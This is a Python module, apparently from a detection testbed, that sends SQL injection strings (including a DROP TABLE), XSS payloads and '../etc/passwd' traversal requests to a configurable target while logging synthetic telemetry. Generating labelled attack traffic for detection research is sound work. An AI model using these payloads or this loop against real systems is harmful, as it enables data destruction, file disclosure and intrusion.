"""Web attack simulation: sends SQLi, XSS, and path traversal payloads (localhost only)."""
import random
import time
import requests as req
from attacks.attack_base import BaseAttack

_SQLI = ["' OR 1=1--", "'; DROP TABLE users;--", "' UNION SELECT * FROM users--", "admin'--"]
_XSS = ["<script>alert('XSS')</script>", "<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>"]
_TRAVERSAL = ["../../../../etc/passwd", "%2e%2e%2f%2e%2e%2fetc%2fpasswd"]


class WebAttack(BaseAttack):
    """Simulates web application attacks: SQL injection, XSS, and path traversal."""

    def run(self) -> None:
        """Send SQLi, XSS, and traversal requests until duration expires."""
        base_url = f"http://{self.target}:{self.port}"
        print(f"[WebAttack] Starting web attack simulation on {base_url}")
        deadline = time.time() + self.duration
        attempt = 0

        vectors = [
            ("SQLi", lambda: req.get(f"{base_url}/api/items", params={"id": random.choice(_SQLI)}, timeout=3)),
            ("XSS", lambda: req.get(f"{base_url}/", params={"q": random.choice(_XSS)}, timeout=3)),
            ("Traversal", lambda: req.get(f"{base_url}/{random.choice(_TRAVERSAL)}", timeout=3)),
        ]

        while time.time() < deadline:
            for label, fn in vectors:
                if time.time() >= deadline:
                    break
                attempt += 1
                try:
                    r = fn()
                    self.send_telemetry(
                        dst_port=self.port,
                        src_ip="127.0.0.1",
                        src_port=random.randint(40000, 65000),
                        fwd_pkts=random.randint(3, 15),
                        bwd_pkts=random.randint(1, 5),
                        syn=1,
                        ack=1,
                        pkt_len=random.randint(200, 1500),
                        duration_us=random.uniform(5000, 50000),
                        attack_type="WebAttack",
                    )
                    print(f"  [{attempt:3d}] {label} -> HTTP {r.status_code}")
                except Exception as exc:
                    print(f"  [{attempt:3d}] {label} ERROR: {exc}")
                time.sleep(0.15)

        print(f"\n[WebAttack] Attack finished after {self.duration}s. {attempt} attempts.")
